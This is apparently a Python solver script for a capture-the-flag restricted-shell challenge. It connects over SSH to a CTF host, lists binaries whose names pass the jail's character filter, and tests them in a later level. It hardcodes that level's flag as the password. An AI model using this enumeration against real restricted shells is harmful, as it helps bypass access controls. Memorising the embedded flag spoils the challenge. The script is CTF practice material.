#!/usr/bin/env python3
import os
import re
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
LEVEL6_PASS = "FLAG-PcttpB5gR3faGUnuf6i1VP90ZMj42IEn"
ALLOWED = set("aghijlmnoquvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-_.[]=+ ")


def read_some(chan, seconds=1.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.5
        time.sleep(0.05)
    return "".join(chunks)


def connect(port, user, password):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(HOST, port=port, username=user, password=password, look_for_keys=False, allow_agent=False, timeout=20)
    chan = client.invoke_shell(term="vt100", width=220, height=80)
    return client, chan


def send_slow(chan, data, chunk=8, delay=0.04):
    for i in range(0, len(data), chunk):
        chan.sendall(data[i : i + chunk])
        time.sleep(delay)


def level1_list_bins():
    client, chan = connect(10218, "level1", "level1")
    out = [read_some(chan, 3.0)]
    chan.sendall("bash\n")
    out.append(read_some(chan, 1.5))
    allowed = "aghijlmnoquvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-_.[]=+"
    cmd = (
        "python3 -c \"import os;"
        f"A=set('{allowed}');"
        "N=set();"
        "[N.update(os.listdir(d)) for d in ['/bin','/usr/bin','/usr/local/bin'] if os.path.isdir(d)];"
        "print('\\n'.join(sorted(n for n in N if n and all(c in A for c in n))))\" >&2\n"
    )
    send_slow(chan, cmd)
    out.append(read_some(chan, 8.0))
    chan.close()
    client.close()
    names = set()
    for line in "".join(out).splitlines():
        line = re.sub(r"\x1b\[[0-9;]*m", "", line).strip()
        if line and not line.startswith(("level1@", ">", "$", "python3 ")):
            if re.fullmatch(r"[A-Za-z0-9_.+=,-]+", line):
                names.add(line)
    return names, "".join(out)


def level6_status(command):
    client, chan = connect(10253, "level6", LEVEL6_PASS)
    read_some(chan, 3.0)
    chan.sendall(command + "\n")
    out = read_some(chan, 3.0)
    chan.close()
    client.close()
    return out.replace("\r", "").replace("\n", "|")


def main():
    names, raw = level1_list_bins()
    allowed_names = sorted(n for n in names if n and all(ch in ALLOWED for ch in n))
    print("RAW_LEVEL1_LIST_START")
    print(raw)
    print("RAW_LEVEL1_LIST_END")
    print("ALLOWED_NAMES")
    print("\n".join(allowed_names))
    interesting = [
        n for n in allowed_names
        if n in {
            "join", "login", "mail", "mailx", "mlabel", "mutt", "nl", "od", "ul", "uniq", "whoami",
            "java", "jjs", "js", "lua", "node", "go", "R", "vi", "vim", "nano", "view", "w3m", "lynx",
            "uuencode", "uudecode", "write", "wall", "mesg", "script", "screen", "tmux", "xargs",
        }
    ]
    print("INTERESTING_PRESENT")
    print("\n".join(interesting))
    for name in interesting:
        out = level6_status(name)
        print(f"LEVEL6 {name!r} -> {out[:240]}")


if __name__ == "__main__":
    main()
